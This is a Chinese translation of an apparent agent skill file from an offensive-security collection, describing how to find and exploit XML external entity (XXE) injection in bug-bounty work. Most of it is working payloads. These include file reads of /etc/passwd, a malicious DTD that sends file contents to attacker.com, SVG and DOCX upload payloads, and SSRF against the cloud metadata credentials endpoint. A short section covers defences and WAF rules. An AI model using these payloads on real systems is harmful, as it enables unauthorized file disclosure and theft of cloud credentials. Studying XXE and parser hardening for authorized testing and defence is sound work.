---
name: xxe-xml-external-entity-injection
title: XML 外部实体（XXE）注入
description: 利用 Web 应用中的 XML 外部实体（XXE）漏洞读取任意文件、执行 SSRF 或发起拒绝服务攻击。当服务器解析来自用户的 XML 输入（如 SAML、SOAP、DOCX 或直接的 XML Payload）时使用本技能。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [xxe, xml, ssrf, arbitrary-file-read, bug-hunting, web-vulnerabilities]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/xxe-xml-external-entity-injection/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# XML 外部实体（XXE）注入

## 使用场景
- 当应用接受 XML 输入时（例如 `Content-Type: application/xml` 或 `text/xml`）。
- 在上传基于 XML 的文件时（DOCX、XLSX、SVG、PDF）。
- 在将 JSON Payload 改为 XML，以观察服务器是否处理它时（Content-Type 走私）。
- 用于读取敏感的本地文件（例如 `/etc/passwd`、`C:\Windows\win.ini`）。
- 用于利用 XML 解析器获取内部 URL，从而升级为服务端请求伪造（SSRF）。


## 前置条件
- 漏洞赏金项目授权的范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：输入检测与 Content-Type 模糊测试

```http
# 概念：检查应用是否原生接受 XML。如果它接受 JSON，尝试
# 将 Content-Type 改为 application/xml 并发送等价的 XML。

# 原始 JSON 请求：
POST /api/authenticate HTTP/1.1
Content-Type: application/json
{"username": "admin"}

# 修改后的 XML 请求：
POST /api/authenticate HTTP/1.1
Content-Type: application/xml
<?xml version="1.0" encoding="UTF-8"?>
<username>admin</username>
```

### 阶段 2：带内 XXE（直接文件读取）

```xml
# 概念：定义一个指向本地文件的外部实体，并在会被反射回 HTTP 响应的
# 参数中引用它。

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
    <productId>&xxe;</productId>
</stockCheck>

# 预期输出：响应中包含 /etc/passwd 的内容，而不是 productId。
```

### 阶段 3：带外（OOB）/ 盲 XXE

```xml
# 概念：如果应用不会在响应中反射实体的值，
# 则迫使 XML 解析器通过 HTTP/DNS 将文件内容发送到你的外部服务器。

# 1. 在你的服务器上托管一个恶意 DTD（Document Type Definition）（http://attacker.com/evil.dtd）：
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfiltrate;

# 2. 发送触发远程 DTD 的利用 Payload：
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>
<stockCheck><productId>1</productId></stockCheck>

# 3. 监控你的 Web 服务器日志。你应该看到类似如下请求：
# GET /?data=WIN-SERVER-01 HTTP/1.1
```

### 阶段 4：通过文件上传实现 XXE（SVG / DOCX）

```xml
# 概念：现代文件格式如 SVG（图像）与 DOCX/XLSX（Office 文档）
# 本质上都是 ZIP 压缩的 XML 文件。

# SVG 图像 XXE Payload：
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
# 将其作为 avatar.svg 上传。当服务器尝试处理或栅格化该图像时，会解析 XXE。

# DOCX XXE：
# 1. 解压 legitimate.docx
# 2. 编辑 word/document.xml 加入 XXE Payload。
# 3. 重新打包为 malicious.docx 并上传。
```

### 阶段 5：XXE 转 SSRF

```xml
# 概念：使用 SYSTEM 实体迫使 XML 解析器向内部元数据端点
# 或管理面板发出 HTTP 请求。

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<stockCheck>
    <productId>&xxe;</productId>
</stockCheck>
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[提交 XXE Payload] --> B{响应中是否包含数据？}
    B -->|是| C[带内 XXE -> 外泄文件]
    B -->|否| D{服务器是否回连 Burp Collaborator？}
    D -->|是| E[盲 OOB XXE -> 托管 malicious.dtd]
    D -->|否| F[尝试基于错误的 XXE 或 SVG/DOCX 形式]
```


## 🔵 蓝队检测与防御
- **禁用外部实体**：决定性的修复方法是配置 XML 解析器，明确禁止外部实体与 DTD。
  - Python（lxml）：`XMLParser(resolve_entities=False)`
  - Java：`factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);`
- **WAF 规则**：阻断包含 `<!ENTITY` 或 `SYSTEM "file://` 的入站请求。
- **Content-Type 校验**：对 Content-Type 头部强制严格匹配。不要仅仅因为头部被修改，就盲目地把 JSON 请求当作 XML 解析。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| XXE | XML 外部实体（XML External Entity）；一种针对解析包含外部实体引用的 XML 输入的应用的攻击 |
| DTD | 文档类型定义（Document Type Definition）；定义 XML 文档的结构以及合法元素与属性 |
| OOB | 带外（Out-Of-Band）；在直接响应被掩盖时，通过替代通道（如 DNS 或出站 HTTP）窃取数据 |

## 输出格式
```
漏洞赏金报告：XXE 导致本地文件读取
=================================================
漏洞：XML 外部实体（XXE）注入
严重程度：高（CVSS 8.6）
目标：POST /api/soap/billing

描述：
该 SOAP API 端点实现了一个不安全的 XML 解析器，会处理外部 DTD 声明。通过注入恶意外部实体，攻击者可以迫使后端服务器读取任意本地文件，并将其内容反射到 HTTP 响应中。

复现步骤：
1. 拦截发往 `/api/soap/billing` 的结账请求。
2. 修改 XML Payload 以包含标准实体声明：
   `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`
3. 将 `&xxe;` 放入 `<customer_id>` 节点中。
4. 发送请求。

影响：
完全泄露本地服务器配置、源代码，并可能升级为内部网络扫描（SSRF）或通过 PHP expect 包装器实现远程代码执行。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[XML External Entity (XXE) Processing](https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing)
- PortSwigger：[XXE Injection](https://portswigger.net/web-security/xxe)
- PayloadAllTheThings：[XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/xxe-xml-external-entity-injection/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
